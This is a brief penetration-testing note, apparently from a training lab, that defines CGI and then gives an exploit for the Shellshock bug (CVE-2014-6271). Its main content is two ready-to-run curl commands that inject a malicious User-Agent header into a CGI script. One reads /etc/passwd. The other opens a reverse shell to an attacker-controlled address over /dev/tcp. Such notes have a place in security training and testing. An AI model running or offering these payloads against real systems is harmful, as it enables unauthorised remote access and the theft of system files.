# Definition
>A Common Gateway Interface (CGI) is used to help a web server render dynamic pages and create a customized response for the user making a request via a web application. CGI scripts and programs are kept in the /CGI-bin directory on a web server and can be written in C, C++, Java, PERL, etc

# CVE-2014-6271
Prerequisites:  
GNU Bash until version 4.3  
Server running the CGI 
```
curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/passwd' bash -s :'' http://10.129.204.231/cgi-bin/access.cgi

curl -H 'User-Agent: () { :; }; /bin/bash -i >& /dev/tcp/10.10.14.38/7777 0>&1' http://10.129.204.231/cgi-bin/access.cgi
```
